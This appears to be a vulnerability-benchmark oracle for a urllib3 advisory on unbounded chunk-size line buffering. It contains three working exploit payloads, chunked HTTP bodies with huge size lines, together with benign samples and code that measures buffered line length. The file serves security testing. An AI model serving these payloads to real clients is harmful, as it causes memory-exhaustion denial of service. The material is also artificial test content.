"""GHSA-vxq7-64xx-v4gw: unbounded chunk-size line buffering in urllib3 < 2.8.0.

HTTPResponse._update_chunk_length() calls self._fp.fp.readline() without a
limit, so a malicious server that sends a very long chunk-size line (with or
without a newline) makes the streaming client buffer all of it in memory.
The fix reads at most 65537 bytes and rejects longer lines.

The oracle measures the effect: the socket file records the length of every
line returned by readline() while the target function is running. If one
chunk-size line longer than 65537 bytes was buffered (the most the fixed
release will ever read), the bug was exploited.
"""

import http.client
import io

import urllib3.response as _ur

PAYLOAD_DESCRIPTION = (
    "the raw body of a chunked HTTP response sent by the server (the status line and "
    "'Transfer-Encoding: chunked' header are added by the oracle). Either a string "
    "(encoded latin-1, else utf-8), a list of strings (concatenated), or an object "
    '{"prefix": str, "repeat": str, "count": int, "suffix": str}, meaning '
    "prefix + repeat*count + suffix (total capped at 8 MB). The oracle streams the "
    "response with urllib3 HTTPResponse.stream() and returns the decoded data."
)

EXPLOITS = [
    {"prefix": "", "repeat": "f", "count": 200000, "suffix": "\r\n0\r\n\r\n"},
    {"prefix": "5\r\nhello\r\n", "repeat": "A", "count": 300000, "suffix": ""},
    {"prefix": "1;ext=", "repeat": "x", "count": 100000, "suffix": "\r\na\r\n0\r\n\r\n"},
]

BENIGN = [
    "5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n",
    "0\r\n\r\n",
    "A\r\n0123456789\r\n0\r\n\r\n",
    "5;name=value\r\nhello\r\n0\r\n\r\n",
    "4\r\nwiki\r\n0\r\nExpires: never\r\n\r\n",
    "00000005\r\nhello\r\n0\r\n\r\n",
    "5 \r\nhello\r\n0\r\n\r\n",
    {"prefix": "1000\r\n", "repeat": "x", "count": 4096, "suffix": "\r\n0\r\n\r\n"},
    {"prefix": "5;ext=", "repeat": "a", "count": 1000, "suffix": "\r\nhello\r\n0\r\n\r\n"},
    "5\r\nhéllö\r\n0\r\n\r\n",
    {"prefix": "5;", "repeat": "a", "count": 60000, "suffix": "\r\nhello\r\n0\r\n\r\n"},
    ["3\r\nabc\r\n", "3;q=1\r\ndef\r\n", "0\r\n\r\n"],
]

_LIMIT = 2 ** 16 + 1  # the most the fixed release's readline() will ever return
_CAP = 8 * 1024 * 1024
_HEAD = b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"


def _enc(s):
    if not isinstance(s, str):
        s = "" if s is None else str(s)
    try:
        return s.encode("latin-1")
    except UnicodeEncodeError:
        return s.encode("utf-8", "replace")


def _body(payload):
    if isinstance(payload, dict):
        prefix = _enc(payload.get("prefix", ""))
        rep = _enc(payload.get("repeat", ""))
        suffix = _enc(payload.get("suffix", ""))
        try:
            count = int(payload.get("count", 0) or 0)
        except (TypeError, ValueError):
            count = 0
        count = max(0, count)
        if rep and count * len(rep) > _CAP:
            count = _CAP // len(rep)
        body = prefix + rep * count + suffix
    elif isinstance(payload, list):
        body = b"".join(_enc(x) for x in payload)
    else:
        body = _enc(payload)
    return body[: _CAP + 4096]


class _Rec(io.BytesIO):
    def __init__(self, data, state):
        super().__init__(data)
        self._state = state

    def readline(self, size=-1):
        if size is None:
            size = -1
        line = super().readline(size)
        if self._state["depth"] > 0:
            if len(line) > self._state["max_line"]:
                self._state["max_line"] = len(line)
        return line


class _Sock:
    def __init__(self, data, state):
        self._data = data
        self._state = state

    def makefile(self, *a, **k):
        return _Rec(self._data, self._state)

    def close(self):
        pass


def setup(workdir):
    return {"state": {"depth": 0, "max_line": 0}, "last_max": 0}


def invoke(func, ctx, payload):
    state = {"depth": 0, "max_line": 0}
    ctx["state"] = state
    ctx["last_max"] = 0
    body = _body(payload)

    cls = _ur.HTTPResponse
    original = cls.__dict__.get("_update_chunk_length")
    target = getattr(func, "__func__", func)

    def wrapper(self, *a, **k):
        state["depth"] += 1
        try:
            return target(self, *a, **k)
        finally:
            state["depth"] -= 1

    error = None
    chunks = []
    cls._update_chunk_length = wrapper
    try:
        raw = http.client.HTTPResponse(_Sock(_HEAD + body, state), method="GET")
        raw.begin()
        resp = cls(
            body=raw,
            headers={"transfer-encoding": "chunked"},
            status=raw.status,
            version=raw.version,
            reason=raw.reason,
            preload_content=False,
            decode_content=False,
            original_response=raw,
        )
        try:
            for part in resp.stream(2 ** 16, decode_content=False):
                chunks.append(part)
        except Exception as e:  # noqa: BLE001
            error = type(e).__name__
        finally:
            try:
                resp.release_conn()
            except Exception:
                pass
    finally:
        if original is not None:
            cls._update_chunk_length = original
        else:
            try:
                del cls._update_chunk_length
            except AttributeError:
                pass
        ctx["last_max"] = state["max_line"]

    data = b"".join(chunks)
    return {
        "data": data[:4096].decode("latin-1"),
        "data_len": len(data),
        "error": error,
        "max_size_line": state["max_line"],
    }


def exploited(ctx, payload, result):
    if isinstance(result, dict):
        try:
            if int(result.get("max_size_line", 0)) > _LIMIT:
                return True
        except (TypeError, ValueError):
            pass
    return False


def side_effect(ctx, payload):
    hit = ctx.get("last_max", 0) > _LIMIT or ctx["state"].get("max_line", 0) > _LIMIT
    ctx["last_max"] = 0
    ctx["state"] = {"depth": 0, "max_line": 0}
    return bool(hit)


def hostile(ctx, payload):
    body = _body(payload)
    start = 0
    n = len(body)
    while start < n:
        idx = body.find(b"\n", start)
        end = n if idx < 0 else idx + 1
        if end - start > 2 ** 16:
            return True
        start = end
    return False
